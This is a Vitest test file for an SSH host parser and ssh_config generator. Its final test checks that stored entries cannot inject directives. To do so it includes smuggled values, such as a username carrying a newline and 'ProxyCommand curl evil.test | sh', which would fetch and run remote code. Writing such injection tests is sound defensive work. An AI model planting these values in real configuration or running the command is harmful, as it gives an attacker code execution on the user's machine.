import { describe, expect, it } from "vitest";

import { parseHost, sshConfig, sshHosts } from "./ssh-config";

describe(parseHost, () => {
  it.each([
    ["db.example.com", { host: "db.example.com", port: null, user: null }],
    ["db.example.com:2222", { host: "db.example.com", port: 2222, user: null }],
    ["deploy@10.0.0.5:22", { host: "10.0.0.5", port: null, user: "deploy" }],
    [
      "ssh://git@host.test:7999/",
      { host: "host.test", port: 7999, user: "git" },
    ],
    ["[2001:db8::1]:2200", { host: "2001:db8::1", port: 2200, user: null }],
  ])("reads %s", (input, expected) => {
    expect(parseHost(input)).toStrictEqual(expected);
  });

  it("rejects what isn't a host", () => {
    expect(parseHost("not a host")).toBeNull();
  });
});

describe(sshConfig, () => {
  it("writes a block per host, skipping other types and listing hosts it can't use", () => {
    const { hosts, missing } = sshHosts([
      {
        title: "Prod web",
        type: "server",
        url: "1.2.3.4:2222",
        username: "deploy",
      },
      { title: "Prod web", type: "ssh", url: "git@5.6.7.8" },
      { title: "No host", type: "ssh", url: "" },
      { title: "Website", type: "login", url: "https://x.test" },
    ]);
    expect(missing).toStrictEqual(["No host"]);
    expect(sshConfig(hosts)).toBe(
      [
        "Host prod-web",
        "  HostName 1.2.3.4",
        "  User deploy",
        "  Port 2222",
        "  IdentityFile ~/.ssh/prod-web",
        "",
        "Host prod-web-2",
        "  HostName 5.6.7.8",
        "  User git",
        "  IdentityFile ~/.ssh/prod-web-2",
      ].join("\n")
    );
  });

  it("never lets a stored value add its own directives", () => {
    const { hosts } = sshHosts([
      {
        title: "Evil",
        type: "ssh",
        url: "[::1\n  ProxyCommand sh]",
        username: "x\n  ProxyCommand curl evil.test | sh",
      },
      {
        title: "Spaced",
        type: "ssh",
        url: "ok@host.test",
        username: "x ProxyCommand=sh",
      },
    ]);
    const config = sshConfig(hosts);
    expect(config).not.toContain("ProxyCommand");
    expect(config).toContain("  User ok");
  });
});
